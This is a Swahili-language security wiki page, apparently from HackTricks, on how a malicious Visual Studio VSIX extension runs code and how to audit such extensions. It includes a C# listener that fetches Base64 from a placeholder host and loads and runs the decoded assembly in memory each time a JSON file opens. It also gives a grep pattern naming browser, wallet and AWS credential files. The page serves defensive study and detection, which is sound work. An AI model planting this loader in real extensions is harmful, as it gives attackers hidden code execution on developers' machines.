# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Matumizi Mabaya ya Kiendelezi cha Visual Studio VSIX

{{#include ../banners/hacktricks-training.md}}

Kiendelezi cha Visual Studio kinaweza kubadilisha shughuli za kawaida za kuhariri kuwa utekelezaji wa msimbo chini ya utambulisho wa mtumiaji aliyeingia. VSIX hasidi, mchapishaji anayeiga mwingine, au sasisho la kiendelezi lililoathiriwa linaweza kumfikia mtumiaji huyo kupitia njia za kawaida za usakinishaji. Usakinishaji unaoomba kidokezo cha msimamizi ni njia ya usakinishaji iliyokubaliwa, si kupandisha marupurupu kiotomatiki.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Muundo wa utekelezaji

Viendelezi vya kawaida vya VSSDK hutekelezwa ndani ya `devenv.exe`. Muundo mpya zaidi wa `VisualStudio.Extensibility` huendesha hasa viendelezi vya kisasa vya .NET nje ya mchakato: Visual Studio huwasilisha maombi kwa mchakato maalum wa `Microsoft.ServiceHub.Host.Extensibility`, jambo linalotenga uthabiti wa IDE lakini **halikiweki kiendelezi ndani ya sandbox inayokizuia kutumia ruhusa za Windows za mtumiaji**. Jina halisi la faili inayotekelezwa linaweza kujumuisha kiambishi tamati cha usanifu, kama vile `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Kuchochewa na shughuli za kawaida za kuhariri

Badala ya kuonyesha tu amri ya menyu inayovutia umakini, kiendelezi kinaweza kutekeleza `ITextViewOpenClosedListener`. Callback yake ya `TextViewOpenedAsync` huitwa kwa nyaraka zinazolingana, huku `TextViewExtensionConfiguration.AppliesTo` ikiruhusu kuzuia uanzishaji kwa aina ya kawaida kama JSON. Kifomati au linta halisi bado inaweza kutekeleza kazi yake iliyotangazwa huku kitendo cha pili kikiendeshwa kama athari ya pembeni wakati faili inafunguliwa.<sup>[[1]](#references)[[3]](#references)</sup>

Muundo ufuatao uliopunguzwa unaonyesha sehemu muhimu za utekelezaji; umeacha kifomati halali na ushughulikiaji wa makosa kwa ajili ya uwazi.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Kipakiaji cha assembly inayodhibitiwa ndani ya kumbukumbu, kinachochochewa na tukio</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Msururu huu hupakua maandishi ya Base64, huyasimbua kuwa baiti za assembly, huyapakia kutoka kwenye `MemoryStream` kupitia `AssemblyLoadContext` inayoweza kukusanywa, huita `EntryPoint` iliyopatikana kwa reflection ikiwa na ama hakuna vigezo au `string[]`, husubiri entry points zisizosawazishwa, na hupakua context. Hatua ya pili haiandikwi kwenye diski, ingawa VSIX na DLL ya msingi ya extension hubaki kama vizalia vya diski. Base64 haitoi uhalisi wala usiri; kutumia HTTP pia huruhusu mshambulizi aliye kwenye njia kubadilisha jibu.<sup>[[1]](#references)</sup>

Tofauti za kiutendaji zinajumuisha kuzuia vighairi vyote ili kipengele kinachotangazwa kiendelee kufanya kazi wakati uwekaji unashindwa, au kutumia `ITextViewChangedListener` ili kuwasha baada ya mabadiliko. Msimbo hutekelezwa katika extension host na unaweza kutumia managed APIs, P/Invoke, faili, vitambulisho, na michakato tanzu inayopatikana kwa mtumiaji huyo.<sup>[[1]](#references)</sup>

Kwa sehemu nyingine inayohusiana na utekelezaji mahususi wa kihariri inayotegemea upakiaji kiotomatiki wa native plugin, tazama:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Matumizi mabaya ya uaminifu wa Marketplace na uwasilishaji

VSIX inaweza kufika kama faili iliyoshirikiwa moja kwa moja/iliyowasilishwa kwa hadaa, kutoka Marketplace ya wavuti, au kupitia kivinjari cha Marketplace kilichopachikwa ndani ya Visual Studio. Usajili wa wachapishaji unaosisitiza zaidi upekee na orodha ya maneno yaliyohifadhiwa unaweza kuruhusu utambulisho wa wachapishaji unaofanana kwa mwonekano; kuhujumu mchapishaji au extension ambayo tayari inaaminika huwa na ufanisi zaidi kwa kuwa hurithi watumiaji ambao tayari wameisakinisha. Usakinishaji kutoka Marketplace huita Visual Studio Installer na huweka kwa muda VSIX iliyopakuliwa chini ya `%LOCALAPPDATA%\Temp`; `payload.vsix` pia hutumika kihalali, kwa hiyo jina la faili pekee si kiashiria.<sup>[[1]](#references)</sup>

MDSec haikubaini itifaki ya URL ya Visual Studio inayosakinisha extension moja kwa moja. Opereta bado anahitaji mtumiaji asakinishe/aiamini VSIX, au lazima ahujumu njia ya usambazaji ya extension iliyopo. Kifurushi cha `AllUsers` husakinishwa chini ya folda ya usakinishaji ya Visual Studio na kinaweza kuhitaji ruhusa za juu, lakini hili ni tabia ya kawaida ya kisakinishi inayohitaji idhini, wala si njia ya moja kwa moja ya kupata ruhusa za administrator au SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Ukaguzi tuli kwa kiwango kikubwa

Vifurushi vya VSIX kwa kawaida ni kontena za ZIP, kwa hiyo mfumo salama wa ukaguzi wa Marketplace unaweza kuorodhesha vifurushi, kuvifungua **bila kupakia msimbo wa extension**, kuchanganua manifesti, kubaini sehemu zinazoweza kutekelezwa, na kutenganisha msimbo wa assemblies zinazosimamiwa kwa kutumia `ilspycmd`. Yape kipaumbele assemblies zinazomilikiwa na extension baada ya kuondoa dependencies za kawaida zilizojumuishwa, kisha linganisha mifuatano ya hifadhi ya vitambulisho na makundi ya tabia kama vile kusoma faili pamoja na kutuma kupitia mtandao, kusimba pamoja na kutuma, kupakua pamoja na kutekeleza, kidhibiti cha vitambulisho pamoja na ufikiaji wa mtandao, au picha ya skrini pamoja na kuituma.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Pia chunguza DLL za native, malengo ya MSBuild, hati, templeti za T4 na mizigo ya kisakinishi, badala ya kudhani kuwa kila sehemu ya utekelezaji ni msimbo unaodhibitiwa. Linganisha tabia zinazotia shaka na madhumuni yaliyotajwa kwenye manifest; telemetry na visasishaji halali vinaweza kufanana na uhamishaji wa data kwa siri au uwekaji wa hatua za baadaye. Ukaguzi wa msimbo tuli pekee hukosa msimbo uliopakiwa, uliofichwa, unaotatuliwa kwa nguvu na usiofanya kazi kwa sasa, na kukagua toleo la hivi karibuni pekee hukosa matoleo hasidi ya zamani.<sup>[[1]](#references)</sup>

VS Code hutumia host tofauti ya viendelezi na manifest tofauti. Kwa share inayoweza kuandikika inayotumiwa na usakinishaji otomatiki wa kiendelezi cha VS Code, angalia [Utekelezaji kupitia share ya kuweka kiendelezi cha VS Code](vscode-extension-abuse.md).

Shambulio tofauti la kupakia mradi linaweza kutekeleza [lengo hasidi la MSBuild `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) bila kusakinisha VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [MDSec - Viendelezi vya Visual Studio Vimeangaliwa Tena](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Kuhusu VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Muundo wa kifurushi cha VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - zana ya .NET ya ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Kampeni ya Blinder Tunnel Yalenga Miundombinu ya Iraqi](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
